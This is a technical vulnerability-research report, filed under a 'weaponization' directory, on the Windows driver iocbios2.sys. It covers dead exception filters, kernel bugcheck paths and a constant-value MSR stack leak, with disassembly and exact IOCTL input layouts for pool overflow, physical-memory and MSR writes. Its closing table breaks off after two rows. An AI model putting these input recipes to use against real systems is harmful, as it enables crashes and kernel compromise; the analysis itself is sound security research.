# iocbios2.sys — Broken SEH exception filters and the 0x2420 faulting-RDMSR path

Work directory: `weaponization/exception-filter-bugs/`  
Target: `iocbios2.sys` 6.5.4.1, SHA-256 `76a302042b11193b7692ee36071f5dc345b62c744e586970d6c3cdb9b1f1e666`, image base `0x140000000`  
Kernel reference: Windows 10 19041.1 `ntoskrnl.exe` + matching `ntkrnlmp.pdb` (GUID `8CF5A3F04362D657F99E7B13A5FF6E22`, age 1, downloaded from MS symbol server)  
Artifacts in this directory: `scope_table.txt`, `scope_table.py`, `ntoskrnl_dispatch_excerpt.txt`, `seh_emu.py`, `ioc_emu.py`, `emulator_exception_proof.txt`, `exc_test.c`, `exc_test.exe`, `fat16_put.py`, `fat16_read.py`, `ntkrnlmp_19041_1.pdb`, `pdb_publics.txt`, plus the QEMU log/screenshot if the run completed.

---

## Executive summary (top findings)

1. **Every non-MSR `__except` in iocbios2.sys is dead code.**
   `.pdata`/`.xdata` parsing finds exactly **10** `__C_specific_handler` scopes. Eight of them share three identical filter bodies (`0x140003482`, `0x14000349F`, `0x1400034BC`) that return `ExceptionRecord->ExceptionCode == 1`. On x64 the filter is a *return value*: `0` = `EXCEPTION_CONTINUE_SEARCH`, `1` = `EXCEPTION_EXECUTE_HANDLER`. Real faults are `0xC0000005` (`STATUS_ACCESS_VIOLATION`, used for both #PF and #GP by Windows), so the filters return `0` and the handler bodies are skipped. Only `IocReadMsr` and `IocWriteMsr` use the compiler sentinel `HandlerAddress == 1` (`__except(1)`), and those two work.

2. **The 8 dead scopes are:** `IocReadMappedPhysical`, `IocWriteMappedPhysical`, `IocPortCommandReadDpc`, `IocPortCommandWriteDpc`, `IocReadPciConfig8`, `IocWritePciConfig8`, `IocWritePortForPhysicalReadDpc`, `IocWritePortForPhysicalWriteDpc`. Exact scope RVAs, filter RVAs and handler targets are in §1 and `scope_table.txt`.

3. **What an escaping fault does is now traced to the instruction level in ntoskrnl 19041.1.** `KiExceptionDispatch` passes `PreviousMode = TrapFrame->Cs & 1`. A ring-0 fault is therefore kernel-mode. `KiDispatchException` runs `RtlDispatchException`; the dead scope returns `ExceptionContinueSearch`, and because no outer frame has an exception handler (`IocDispatchDeviceControl` has only a GS handler; `IopXxxControlFile`'s `__except(1)` scopes do **not** cover its `IopSynchronousServiceTail` call at `0x1405e0dd9`; `IopCallDriverReference`, `IofCallDriver`, `NtDeviceIoControlFile` have no `__C_specific_handler`), execution reaches `KeBugCheckEx(0x1E, ExceptionCode, ExceptionAddress, ExceptionInformation[0], ExceptionInformation[1])`. Practical effect: the recoverable `NTSTATUS 0xC0000003` recovery is replaced by a **kernel bugcheck 0x1E**, and cleanup (`MmUnmapIoSpace`, pool frees, `KeSetEvent`) is skipped. In the DPC scopes this happens at IRQL 2.

4. **The 0x2420 “faulting-RDMSR stack leak” is real but leaks a constant, not arbitrary stack.** `IocReadMsrToBuffer` ignores `IocReadMsr`'s failure and `memcpy_s`es its uninitialised 8-byte `Src` local to the user output while the dispatcher forces `Status=0`, `Information=8`. But `Src` aliases **exactly** the dispatcher's first home/shadow slot (`[rsp]` at the call = dispatcher `rbp-0x80`), and the immediately preceding gate helper `IocCallerHasAuditOrEnvironmentPrivilege` unconditionally spills the two privilege LUIDs there: `0x15` (`SeAuditPrivilege` low LUID) at `[rax+8]` and `0x16` (`SeSystemEnvironmentPrivilege`) at `[rax+0x10]` before calling `SeSinglePrivilegeCheck`. No instruction between the helper and `IocReadMsrToBuffer` overwrites that slot. Therefore a faulting allowed RDMSR returns **`0x0000000000000015` with success**, deterministically, on this driver build. It is an **MSR-existence/fault oracle and status-forger**, not a KASLR/pointer disclosure. Verified in Unicorn with the real handler and call-site breakpoint.

5. **Related verified micro-bugs** (from broker relays, independently reproduced here):
   - `0x89FF2440` DPC `IocApplyMsrUpdateDpc`: when `IocReadMsr` faults in the RMW path (`mask != ~0`), the uninitialised stack local `Value` is used as the new MSR value (`IocWriteMsr`), an **uninitialised-stack-to-MSR write**. Reproduced: prefilling the emulator stack with `0xCC` makes `IocWriteMsr(0x300, 0xCCCCCCCCCCCCCCCC)`.
   - `0x89FF2018` with cached physical address (`0x248C`): `IocReadPhysicalBufferOnBsp` maps only `0xC00` bytes but copies `size` bytes into it, so `size > 0xC00` overflows the mapping exactly like `0x201C`. Reproduced: size `0x2000` writes `5120` bytes past a `0xC00` mapping.
   - `0x89FF2444` status bug: a disallowed MSR slot sets `Irp->IoStatus.Status = 0xC0000022` and then the code calls `IocCollectTimedProcessorSample` and overwrites status to `0` and `Information = 0x818`, while still issuing `RDMSR` for the disallowed index. Reproduced with `0xDEADBEEF`.
   - `0x89FF2484` has no `IN`: despite its name, `IocPortCommandReadDpc` only executes `__outbyte(port, data)` and echoes `{cmd,0}` from the Input SystemBuffer. The dead DPC filter around it guards only an `OUT` plus nonpaged-pool stores.

---

## 1. Complete SEH map (exact scopes from `.pdata`/`.xdata`)

`__C_specific_handler` is at RVA `0x3276` (`0x140003276`). The `HandlerAddress == 1` special value means unconditional `EXCEPTION_EXECUTE_HANDLER`; otherwise `HandlerAddress` is the RVA of the filter function. `JumpTarget` is the RVA of the handler body. Full disassembly is in `scope_table.txt`.

| Protected function | Function RVA | Scope begin..end | Handler filter | Jump target | What the scope protects |
|---|---:|---|---:|---:|---|
| `IocReadMappedPhysical` | `0x10B0` | `0x1106..0x1119` | `0x3482` `IocFilterExceptionCodeOne_3482` | `0x1119` | `memcpy_s(Destination, v6, MmMapIoSpace(pa, v6), v6)`; return address `0x1117` is inside the scope |
| `IocWriteMappedPhysical` | `0x1144` | `0x119A..0x11AD` | `0x3482` | `0x11AD` | `memcpy_s(MmMapIoSpace(pa, v6), v6, Source, v6)`; return address `0x11AB` is inside the scope |
| `IocReadMsr` | `0x13D8` | `0x13E9..0x13FC` | constant `1` (**works**) | `0x13FC` | `rdmsr` at `0x13E9` and store to `*Value` |
| `IocWriteMsr` | `0x140C` | `0x1410..0x1420` | constant `1` (**works**) | `0x1420` | `wrmsr` at `0x1417` |
| `IocPortCommandReadDpc` | `0x1430` | `0x1468..0x1498` | `0x349F` `IocFilterExceptionCodeOne_349F` | `0x1498` | DPC call to `IocWriteIoPortCommandByte` (`__outbyte`) |
| `IocPortCommandWriteDpc` | `0x14D0` | `0x1509..0x153B` | `0x349F` | `0x153B` | DPC call to `IocWriteIoPortCommandByte` (`__outbyte`) |
| `IocReadPciConfig8` | `0x2660` | `0x2682..0x26A0` | `0x34BC` `IocFilterExceptionCodeOne_34BC` | `0x26A0` | call `HalGetBusDataByOffset(PCIConfiguration, bus, slot, buf, offset, 8)` |
| `IocWritePciConfig8` | `0x29A8` | `0x29D3..0x29F5` | `0x34BC` | `0x29F5` | call `HalSetBusDataByOffset(..., 8)` |
| `IocWritePortForPhysicalReadDpc` | `0x3030` | `0x3060..0x307C` | `0x34BC` | `0x307C` | DPC call to `IocWriteIoPortByte` (`__outbyte`) |
| `IocWritePortForPhysicalWriteDpc` | `0x30C0` | `0x30F0..0x310F` | `0x34BC` | `0x310F` | DPC call to `IocWriteIoPortByte` (`__outbyte`) |

All three filter bodies are byte-for-byte equivalent in effect:

```asm
; 0x140003482 (identical logic at 0x349F / 0x34BC; only stack-probe prologue differs)
mov  rax, [rcx]      ; rcx = _EXCEPTION_POINTERS*; [rcx] = ExceptionRecord*
mov  ecx, [rax]      ; ExceptionRecord->ExceptionCode
xor  eax, eax
cmp  ecx, 1
sete al              ; returns 1 only for ExceptionCode == 1
ret
```

Who calls the protected functions:

- `IocReadMappedPhysical` ← `IocReadPhysicalRange` ← `IocDispatchDeviceControl` for `0x89FF2450` and `0x89FF2460`.
- `IocWriteMappedPhysical` ← `IocWritePhysicalRange` ← `0x89FF2454` and `0x89FF2464`.
- `IocReadPciConfig8` ← `0x89FF244C`, `0x89FF2450`, `0x89FF2454`.
- `IocWritePciConfig8` ← `0x89FF2458`.
- `IocPortCommandReadDpc` / `WriteDpc` ← `IocReadPortCommandOnBsp`/`IocWritePortCommandOnBsp` ← `0x89FF2484`/`0x89FF2488` (DPC at IRQL 2).
- `IocWritePortForPhysicalReadDpc` / `WriteDpc` ← `IocReadPhysicalBufferOnBsp`/`IocWritePhysicalBufferOnBsp` ← `0x89FF2018`/`0x89FF201C` (DPC at IRQL 2).
- `IocReadMsr` ← `0x2420`, `0x2424`, `0x2440` DPC, `0x2444` DPC, `IocReadMsr300Byte1` (used by `0x244C`/`0x2458`).
- `IocWriteMsr` ← `0x2424`, `0x2430`, `0x2440` DPC.

**Note:** `IocDispatchDeviceControl` itself has a `__GSHandlerCheck` unwind entry (flags 3) but no C scope table. It only checks the GS cookie; it is not an exception handler.

---

## 2. Why the filters are dead, proven from `__C_specific_handler`

ntoskrnl 19041.1 `__C_specific_handler` is at RVA `0x3790B0`. Its scope loop (around RVA `0x37911B..0x37919C`) does:

```text
rbp = ControlPc - ImageBase
for each scope record:
    if ControlPc < BeginAddress or ControlPc >= EndAddress: next
    handler = record.HandlerAddress
    if handler == 1: execute handler (unconditional)
    else:
        filter_result = handler(ExceptionPointers, EstablisherFrame)
        if filter_result < 0: return ExceptionContinueExecution   ; 0
        if filter_result <= 0: next scope                        ; 0 = CONTINUE_SEARCH
        execute handler via RtlUnwindEx(..., JumpTarget, ...)
return ExceptionContinueSearch (1)
```

The scope record format used by that code (with the `Count` dword at `[rbx]`) is `{BeginAddress, EndAddress, HandlerAddress, JumpTarget}` per 16-byte entry.

So for `ExceptionCode = 0xC0000005`, the three `*_ExceptionCodeOne_*` filters return `0`, the loop finds no more entries in the function's scope table, and returns `ExceptionContinueSearch`. `RtlDispatchException` (RVA `0x248350`) then unwinds to the caller frame. There is **no** second scope in these functions.

The only way those handler bodies run is if `ExceptionRecord->ExceptionCode == 1` (`STATUS_WAIT_1`). Nothing in the protected calls (`memcpy_s`, `__outbyte`, `HalGetBusDataByOffset`, `HalSetBusDataByOffset`) raises code 1. Hardware #PF/#GP reasons arrive as `0xC0000005`; #UD is `0xC000001D`; #DE is `0xC0000094`; #BP/#DB are `0x80000003/0x80000004`. A user cannot inject an exception with code 1 into a ring-0 driven syscall. Thus the eight handler blocks are unreachable except by another kernel write primitive.

`IocReadMsr`/`IocWriteMsr` are different: their `.xdata` records have `HandlerAddress = 1` and the compiler generates no filter. Their handler bodies at `0x13FC`/`0x1420` are reached for **any** exception (including `STATUS_ACCESS_VIOLATION`) and return `0xC0000001`. This is the correct MSVC spelling of `__except(EXCEPTION_EXECUTE_HANDLER)`. The driver mixes both authoring idioms (`__except(1)` in the two MSR helpers, `__except(ExceptionRecord->ExceptionCode == 1)` everywhere else), which explains the mistake.

---

## 3. Ring-0 exception dispatch path: crash instead of recovery

From Windows 10 19041.1 ntoskrnl (`ntkrnlmp.pdb` symbols):

- `KiExceptionDispatch` RVA `0x3AF740` (also `KxExceptionDispatchOnExceptionStack` RVA `0x39E6C0`) supplies the `PreviousMode` argument to `KiDispatchException`:

```text
3af7e3: mov  r9b, byte ptr [rbp+0xf0]   ; TrapFrame->Cs (low byte)
3af7ea: and  r9b, 1                      ; 1 = user mode, 0 = kernel mode
3af7ee: mov  byte ptr [rsp+0x20], 1      ; FirstChance = 1
3af7f3: lea  r8, [rbp-0x80]              ; TrapFrame
3af7f7: mov  rdx, rsp                    ; ContextRecord
3af7fa: mov  rcx, rax                    ; ExceptionRecord
3af7fd: jne  0x1403af867                 ; UserMode path
3af867: call KiDispatchException
```

- `KiDispatchException` RVA `0x2CCC50`. For `PreviousMode == KernelMode` (`r12b == 0`):
  - Calls `KdTrap` and then `RtlDispatchException` at `0x2CCDD1`.
  - If `RtlDispatchException` returns false (`je 0x14040507F`), it calls `KdTrap` again and then:

```text
4050a3: movsxd rdx, dword ptr [rbx]         ; Parameter1 = ExceptionCode
4050a6: mov    rax, qword ptr [rbx+0x28]    ; ExceptionInformation[1]
4050aa: mov    qword ptr [rsp+0x20], rax    ; Parameter4 = ExceptionInformation[1]
4050af: mov    r9, qword ptr [rbx+0x20]     ; Parameter3 = ExceptionInformation[0]
4050b3: mov    r8, qword ptr [rbx+0x10]     ; Parameter2 = ExceptionAddress
4050b7: mov    ecx, 0x1e                    ; KMODE_EXCEPTION_NOT_HANDLED
4050bc: call   KeBugCheckEx
```

So an escaped exception in any dead scope produces **bugcheck `0x1E`** (not 0x8E) with parameters `{ExceptionCode, ExceptionAddress, ExceptionInformation[0], ExceptionInformation[1]}`. For a page fault in `memcpy_s`, Parameter1 is `0xC0000005`, Parameter2 is the ntoskrnl `memcpy` RIP (or a driver RIP for a fault in driver code), Parameter3 is 0=read / 1=write, Parameter4 is the faulting VA. On a live/remote-debugged VM this reveals the fault site; on a normal reboot it is post-mortem only (KASLR reseeds on reboot).

- **No outer SEH catches it** (all verified from ntoskrnl `.pdata` and disassembly):
  - `IocDispatchDeviceControl` (`0x140001570`): only `__GSHandlerCheck` unwind info.
  - `IopXxxControlFile` RVA `0x5E0844`: has seven `__except(1)` scopes, but the call to `IopSynchronousServiceTail` is at `0x5E0DD9` and is **not** inside any of them (`0x5E08D9-0x5E0980`, `0x5E0A6C-0x5E0A86`, `0x5E0CB7-0x5E0D4A`, `0x5E0DF2-0x5E0E45`, `0x5E0F9C-0x5E0FE1`, `0x5E10A0-0x5E1117`, plus `0x770647-0x770665`). The scopes cover probe/copy/MDL setup only.
  - `IopSynchronousServiceTail` RVA `0x5E1304`: no handler (`flags=0`).
  - `IopCallDriverReference` RVA `0x287B3C`: no handler.
  - `IofCallDriver` RVA `0x287CD0`: no handler.
  - `NtDeviceIoControlFile` RVA `0x5E07E0`: no handler.

Consequences and limits:

- **Cleanup is skipped.** In `IocReadMappedPhysical`/`IocWriteMappedPhysical` the handler body at `0x1119`/`0x11AD` both returns `0xC0000003` **and** calls `MmUnmapIoSpace` with saved `(base, size)` (`[rsp+0x50]/[rsp+0x58]`). With the filter dead, the mapping is not unmapped (in the hypothetical case some outer handler continued), and in the normal case the system bugchecks.
- **DPC scopes run at DISPATCH_LEVEL, IRQL 2.** `IocPortCommand*Dpc` and `IocWritePortForPhysical*Dpc` are queued via `KeInsertQueueDpc` and the caller momentarily writes CR8=2 around insertion. If one of their `__try` bodies faulted, the exception escapes the DPC at IRQL 2, `KiDispatchException` takes the kernel path (DPC trap frame CS=0x10), and bugchecks 0x1E. If the code were ever caught above the DPC, the caller would hang forever in `KeWaitForSingleObject(Timeout=NULL)` because `KeSetEvent` is skipped. There is no IRQL-violation bugcheck `0xA` in this path; it fails as an unhandled kernel exception.
- **No nested fault mechanism.** The filter bodies are short, nonpaged code and the `_EXCEPTION_POINTERS` record built by `__C_specific_handler` on its stack is valid. A filter does not fault. The handlers themselves are never entered.

---

## 4. Which faults can actually be induced in each dead scope?

### 4.1 `IocReadMappedPhysical` / `IocWriteMappedPhysical` — the only practical dead-filter crash surface

The scope covers only the `memcpy_s` call setup and the call itself. The call's return address (`0x1117` read / `0x11AB` write) lies inside the scope (`0x1106..0x1119` / `0x119A..0x11AD`), so when the `nt!memcpy` callee page-faults, `RtlVirtualUnwind`/`RtlDispatchException` evaluates the driver frame's scope at the right ControlPc.

Reachable IOCTL paths and exact inputs (all METHOD_BUFFERED; `Length` = OutputBufferLength, `Options` = InputBufferLength):

- **`0x89FF2450`** (read physical through PCI-derived base):
  - Input ≥ 8, Output ≥ `size` (`Options >= 8`, `Length >= *((u32*)in+1)`, both plus gate `SeAuditPrivilege || SeSystemEnvironmentPrivilege`).
  - `in[0..3]` = selector; `in[4..7]` = `size`.
  - All selectors 0..11 perform the same fixed PCI config read bus 0/device 0/function 0/offset `0x48`; the selector chooses one of 12 fixed offsets (`0x5918..0x5E08`). `PhysicalAddress = (config_dword_0x48 & 0x7FFFFF8000) + offset`. If the HAL read does not write the buffer, `MasterIrp` still holds the input qword, so the masked base comes from `in[0..7]` (input-controlled up to 2 GiB, 32 KiB-aligned) — important for fault shaping.
  - `IocReadPhysicalRange` then calls `IocReadMappedPhysical(Destination=MasterIrp, size, phys)` → `MmMapIoSpace(phys, size, MmCached)`, then `memcpy_s` into the system buffer.
  - Because OutputLength ≥ size, the destination is valid; a fault must come from the mapped physical source (hardware-dependent, e.g. non-existent MMIO/absent memory) or from the HAL/scope itself.
- **`0x89FF2460`** (HPET read; **the easiest overflow/fault path**):
  - Input ≥ 8, Output ≥ 8 only. `in[0..3]` must be one of 12 fixed HPET physical addresses (`0xFED00000`, `0xFED00010`, `0xFED000F0`, `0xFED01000`, `0xFED01010`, `0xFED010F0`, `0xFED02000`, `0xFED02010`, `0xFED020F0`, `0xFED03000`, `0xFED03010`, `0xFED030F0`); `in[4..7]` = `size` (unbounded 32-bit).
  - `IocReadPhysicalRange` copies `size` bytes into the system buffer. With `InputLength=8, OutputLength=8`, the system buffer is only an 8-byte pool block. This is the existing `0x2460` pool overflow (size `0x4000` produced BSOD 0x50 in the old run because corruption happened after `memcpy`).
  - With a large `size` (e.g. `0x100000`), if the `memcpy_s` destination crosses an unmapped nonpaged-pool page **inside** `memcpy_s`, the dead filter converts what the author intended to be a recoverable `0xC0000003` into bugcheck `0x1E`. This requires pool/address placement; it is probabilistic, not guaranteed. (QEMU test in progress; see §8.)
- **`0x89FF2454`** (write physical through PCI-derived base):
  - Input layout: `selector` at +0, `size` at +4, data from +8. Requires Input ≥ `size+8` (for `size>1`) and Output ≥ 4; selectors that reach the write path are `{3,4,5,9,10,11}` (verifier's dynamic result; others return `0xC0000022`). Physical base same `config_dword_0x48 & 0x7FFFFF8000` + offset; `IocWriteMappedPhysical` maps and copies attacker data to physical memory. Fault on write is hardware-dependent.
- **`0x89FF2464`** (write HPET):
  - Input layout: `selector` at +0 (`0xFED00010`, `0xFED01010`, `0xFED02010`, `0xFED03010`), `size` at +4, data from +8; Input ≥ size+8, Output ≥ 4; gate. `IocWriteMappedPhysical` maps the fixed physical base and copies `size` bytes from the pool buffer to MMIO. Fault on MMIO writes is hardware-dependent.
- **Fault sources realistically inducible:** a page fault delivered to `KiDispatchException` (or #GP/#UD/#MC) from the `0x2460` destination overflow or an unbacked mapped physical address. **Important QEMU observation:** the 1 MiB `0x2460` run printed `Stop code: PAGE FAULT IN NONPAGED AREA` (0x50), not 0x1E. Windows can raise 0x50 directly in the page-fault/memory-manager path for a bad nonpaged-pool address (bugcheck 0x50 is not a `__try`-catchable exception), so not every `memcpy_s` fault in this scope reaches `KiDispatchException`; the dead filter changes the outcome only for faults that are actually reflected as exceptions (e.g., a #PF the MM forwards, #GP, #MC, or an invalid/paged address). Treat the 0x1E crash as conditional on the fault class, not universal for all `0x2460` overflows.

### 4.2 `IocPortCommandReadDpc` / `IocPortCommandWriteDpc` and `IocWritePortForPhysicalRead/WriteDpc` — dead code with no practical fault source

The whole protected body is:

- `IocPortCommand*Dpc`: stores args, calls `IocWriteIoPortCommandByte(Command, ..., Port, ...)`, which is just `__outbyte(Port, Command)` plus two stack stores, then stores `CommandOut` to `CommandBlock+0x70`. Both the port (16-bit, input offset +4) and command are attacker-controlled, but `OUT DX, AL` at CPL0 cannot #GP/#PF (IOPL is irrelevant at CPL0; port 0..0xFFFF is encodable). The block is a valid nonpaged pool allocation (`PoolType=0x200`, tag `SIMI`/`SIMW`), and the stack out-params are valid. No fault can occur from these instructions on x86/x64. (The name "PortCommandReadDpc" is misleading: there is no x86 `IN` in the driver; it only OUTs and echoes the input command.)
- `IocWritePortForPhysical*Dpc`: same `__outbyte(Port, Value)` via `IocWriteIoPortByte`, then stores to `TransferContext+0x70`; no fault.
- Therefore these four dead scopes are defensive dead code; an attacker can trigger them only after independently corrupting the DPC's pool context or stack. If that happened, the result would be a bugcheck 0x1E at IRQL 2 (plus a possibly deadlocked waiter if something caught it).

### 4.3 `IocReadPciConfig8` / `IocWritePciConfig8` — dead code unless HAL data is corrupted

- `IocReadPciConfig8` passes `PCIConfiguration` (4), bus, decoded slot `(PciAddress[1]&0x1F)|(0x20*(PciAddress[2]&7))`, `Buffer=MasterIrp`, offset `PciAddress[3]`, length 8 to `HalGetBusDataByOffset`.
- `IocWritePciConfig8` passes the decoded slot, `Buffer=PciAddressAndData+4`, offset, length 8 to `HalSetBusDataByOffset`, then stores the status.
- Caller-controlled values are limited: bus is 0 or MSR `0x300` byte 1 (can be set via `0x2424`/`0x2440`); slots/offsets are fixed by the selectors: `0x244C` uses bus 0/device 0/function 0/offset `0x48` for selector 0, or bus from MSR 0x300 with slot `0x0A` or `0x1E` and offset `0xD8`/`0xE8` for selectors 1..4; `0x2458` uses slot `0x0A`/`0x1E` offset `0xD8`/`0xE8` with bus from MSR 0x300 for selectors 1..4.
- Windows 10 19041 `HalGetBusDataByOffset` (`RVA 0x33FFF0`) only dispatches for BusDataType 4; it checks the bus against `HalpMaxBusNumber`, then calls `HalpReadPCIConfig` (`0x340164`) → `HalpValidPCISlot` (`0x3401E4`) → `HalpPCIConfig` (`0x2F1FB0`). `HalpValidPCISlot` rejects slot ≥ 0x100; for slots with bits 5..7 set (`0x0A/0x1E` actually <0x20 so returns true), and `HalpPCIConfig` tries `HalpPciAccessMmConfigSpace` (returns false if bus not in an MCFG segment) then `HalpPciAccessIoConfigSpace` (legacy CF8/CFC), which cannot fault at CPL0. Bus 0..255 with fixed offsets 0x48/0xD8/0xE8 cannot push offset+length past 0x1000. So the HAL calls are effectively fault-free for attacker-reachable arguments; the dead filter is boilerplate unless the HAL's internal tables are already corrupted.
- Note also that `IocReadPciConfig8` always returns `0` (its `NTSTATUS` local is initialized to 0 and never changed in the non-exception path); callers such as `0x244C` ignore HAL's returned byte count, so PCI failures are silently reported as success (status/info effects are covered in other agents' reports).

### 4.4 `IocReadMsr` / `IocWriteMsr` — the two working filters

Both use `HandlerAddress = 1`, verified by executing the real driver code in Unicorn with a real emulated #GP on `RDMSR` and resuming at the handler body:

- `IocReadMsr(0x606, &value)` at `0x1400013D8` with a trapped `RDMSR`: handler at `0x1400013FC` runs → `EAX = 0xC0000001`, `value` untouched. This is correct recovery (only the uninitialised destination in `IocReadMsrToBuffer` makes it leak).
- `IocWriteMsr` returns `0xC0000001` on a trapped `WRMSR`.
- Because the caught status is returned to callers, most IOCTLs hide it (see §6); the `__except(1)` itself is not buggy.

---

## 5. The 0x2420 faulting-RDMSR path: exact stack aliasing and the constant 0x15

### 5.1 Root cause

`IocReadMsr` (`0x13D8`):

```asm
13d8: sub rsp, 0x18
13dc: mov r8, rdx            ; Value pointer
13df: mov eax, 0xC0000001
13e4: test rdx, rdx
13e7: je  exit
13e9: rdmsr                  ; #GP -> filter=1 handler
13eb: shl rdx, 0x20
13ef: or  rax, rdx
13f2: mov [r8], rax          ; *Value = MSR
13f5: xor eax, eax
13f7: mov [rsp], eax
13fa: jmp exit
13fc: mov eax, 0xC0000001    ; handler: does NOT write *Value
1401: mov [rsp], eax
1404: add rsp, 0x18
1408: ret
```

`IocReadMsrToBuffer` (`0x7298`):

```asm
7298: push rbx
729a: sub rsp, 0x20
729e: mov ecx, [rcx]         ; *MsrIndex
72a0: mov rbx, rdx           ; Destination
72a3: lea rdx, [rsp+0x30]    ; &Src  (UNINITIALISED local)
72a8: call IocReadMsr        ; return value IGNORED
72ad: mov edx, 8
72b2: lea r8, [rsp+0x30]     ; &Src
72b7: mov r9d, edx
72ba: mov rcx, rbx
72bd: call memcpy_s          ; copies Src[8] to Destination
```

The 0x2420 dispatcher branch calls `IocReadMsrToBuffer(MsrIndex, Destination=MasterIrp)` and then unconditionally sets `Irp->IoStatus.Status = 0`, `Information = 8` (`0x16dd..0x16e8`). So a #GP during RDMSR is invisible: DeviceIoControl succeeds with 8 bytes.

### 5.2 Why those 8 bytes are always 0x15 (on this build)

Compute the frame addresses in `IocDispatchDeviceControl` (`0x1570`):

```text
entry RSP = X
1570:  mov [rsp+0x18], rbx      ; caller home slot (not our slot)
1575:  push rbp/rsi/rdi/r12/r13/r14/r15   ; 7 pushes -> X-0x38
1580:  mov rbp, rsp
1583:  sub rsp, 0x80            ; dispatcher RSP = X-0xB8 = rbp-0x80
```

At the call to `IocReadMsrToBuffer` (`0x16d8`), `RSP = rbp-0x80`. The call pushes the return address at `rbp-0x88`, then the callee pushes `rbx`/subtracts 0x20, so its local `Src` is `[rsp+0x30] = (rbp-0x90) + 0x30 = rbp-0x80` — **the dispatcher's first home/shadow slot**.

Now inspect `IocCallerHasAuditOrEnvironmentPrivilege` (`0x73DC`), which is called immediately before the allow-list check at `0x16b8`:

```asm
73dc: mov rax, rsp                    ; rax = callee entry RSP = dispatcher RSP-8 = rbp-0x88
73df: mov [rax+0x18], rbx             ; save caller RBX
73e4: sub rsp, 0x20
73e8: mov dl, [rcx+0x40]              ; Irp->RequestorMode
73eb: mov rdi, rcx
73ee: mov qword ptr [rax+8], 0x15     ; <-- dispatcher RSP (rbp-0x80) = SeAuditPrivilege LUID
73f8: mov rcx, [rax+8]
73fc: mov qword ptr [rax+0x10], 0x16  ; rbp-0x78 = SeSystemEnvironmentPrivilege LUID
7404: call SeSinglePrivilegeCheck
...
```

Then only `IocMsrIndexIsAllowed` is called (`0x16c4`, a leaf loop with no stack writes) before `IocReadMsrToBuffer` (`0x16d8`). No instruction in the dispatcher writes `rbp-0x80` between the helper and the copy (`mov [rsp+...]` search of the dispatcher shows only the entry `[rsp+0x18]` save). Hence `Src = 0x0000000000000015` every time `IocReadMsr` faults.

This was verified two ways in Unicorn (`emulator_exception_proof.txt`):

```text
=== 2. 0x2420: real RDMSR #GP -> filter=1 handler -> 0x15 leak ===
  trapped at RDMSR rip=0x1400013e9 rcx=0x606 rsp=0x7ff0001ff6f0
  after resume@handler: status=0x0 info=0x8 out=1500000000000000
  at call IocReadMsrToBuffer: rsp=0x7ff0001ff740 [rsp]=0x15 [rbp-0x80]=0x15
```

(The first test uses the real `IocReadMsr` code and resumes at the real handler `0x1400013FC`; the second sets a breakpoint at `0x1400016D8` and confirms `[rsp] == [rbp-0x80] == 0x15`.)

### 5.3 Which allowed MSR indexes can fault

`IocAllowedMsrIndexes` is at RVA `0x41A0`, 46 `ULONG`s:

```text
0x10, 0x35, 0x8b, 0xce, 0x150, 0x194, 0x198, 0x199, 0x19c, 0x1a0,
0x1a2, 0x1ac, 0x1ad, 0x1ae, 0x1af, 0x1b1, 0x1fc, 0x300, 0x30a, 0x30b,
0x38d, 0x38f, 0x601, 0x602, 0x606, 0x610, 0x611, 0x614, 0x620, 0x621,
0x638, 0x639, 0x640, 0x641, 0x690, 0x6b0, 0x648, 0x649, 0x64a, 0x64b,
0x64c, 0x64f, 0x770, 0x774, 0x1aa, 0x17
```

Many are Intel model-specific MSRs (RAPL/PKG power, turbo ratio limits, HWP, uncore/perf). On CPUs that do not implement a given index (e.g., AMD CPUs and older/different Intel generations), `RDMSR` raises `#GP`, which Windows maps to `STATUS_ACCESS_VIOLATION` (`0xC0000005`). The existing `iocresult_safe.txt` WinPE scan on QEMU `-cpu max` shows all 46 read back values including zeros; that does **not** disprove the fault path — QEMU TCG's `helper_rdmsr` default branch explicitly returns 0 for unknown MSRs (QEMU 11.1.2, `target/i386/tcg/system/misc_helper.c`: `/* XXX: exception? */ val = 0; break;`). On real hardware the faulting-index scenario is easy to hit.

Fault behavior summary:
- `0x2420`: fault → `0x15` (constant) with success/8 bytes.
- `0x2424`: `IocUpdateMsrBits` initialises `v8 = 0`, calls `IocReadMsr` and ignores failure; then `IocWriteMsr(index, value | 0&~mask)` and dispatcher forces success/4 bytes. No stack read; fault hidden.
- `0x2430`: `IocWriteMsrValue` returns `0xC0000001` on `WRMSR` fault, but dispatcher overwrites status success/4 bytes.
- `0x2440` DPC: `IocApplyMsrUpdateDpc` uses uninitialised `Value` on read fault and writes it (see §5.4); status always success/4.
- `0x2444`: `IocCollectTimedProcessorSample` memsets the 0x818 sample to 0 before DPC reads; a faulting slot remains 0, not a stack leak. Dispatcher overwrites status success/0x818. (Separate bug: disallowed MSR indices are still read, and status is not 0xC0000022.)
- `IocReadMsr300Byte1` (used by 0x244C/0x2458): initialises `Valuea=0`; returns `0xC0000001` to caller, so visible as status 0xC0000022 if MSR 0x300 faults.

### 5.4 Related 0x2440 uninitialised-stack-to-MSR write (independently reproduced)

`IocApplyMsrUpdateDpc` (`0x3190`) logic:

```c
if (*(u64*)(Update+0xC) == ~0ULL) v6 = *(u64*)(Update+0x14);
else if (IocReadMsr(*(u32*)Update, &Value) < 0) v6 = Value;   // UNINITIALISED stack local
else v6 = *(u64*)(Update+0x14) | (Value & ~*(u64*)(Update+0xC));
IocWriteMsr(*(u32*)Update, v6);
```

`Update` layout (0x2440 input, 0x1C bytes): `u32 msr_index @0`, `u64 ProcessorMask @4`, `u64 mask @0xC`, `u64 new_value @0x14`; the dispatcher also copies input `0x10..0x1B` into the local `MaxCount`, and copies eight bytes from input +0x14 as the value. With emulator stack prefilled `0xCC`, a faulting `RDMSR` led to:

```text
IocReadMsr 0x300 -> fail 0xC0000001
IocWriteMsr(0x300, 0xCCCCCCCCCCCCCCCC)
```

A real-system exploit needs a model-specific MSR whose `RDMSR` #GPs but whose `WRMSR` succeeds (or a transient read fault); otherwise `IocWriteMsr`'s working filter swallows the write fault and only the write is lost. Still, it is a genuine uninitialised-stack channel into MSR state and is worth noting for CPUs with write-only/partially-readable model-specific MSRs.

---

## 6. Fault/status handling matrix for the affected IOCTLs

| IOCTL | Protected path | On exception when filter works | On exception today (dead filter) | Status returned to caller |
|---|---|---|---|---|
| `0x89FF2420` | `IocReadMsr` (`filter=1`) | caught → `IocReadMsrToBuffer` copies uninit `Src` (0x15) | same; **no crash** | `0`, `Info=8` |
| `0x89FF2424` | `IocReadMsr`, `IocWriteMsr` | caught; read fault yields old=0; write fault → status C0000001 | same; status forced to success | `0`, `Info=4` |
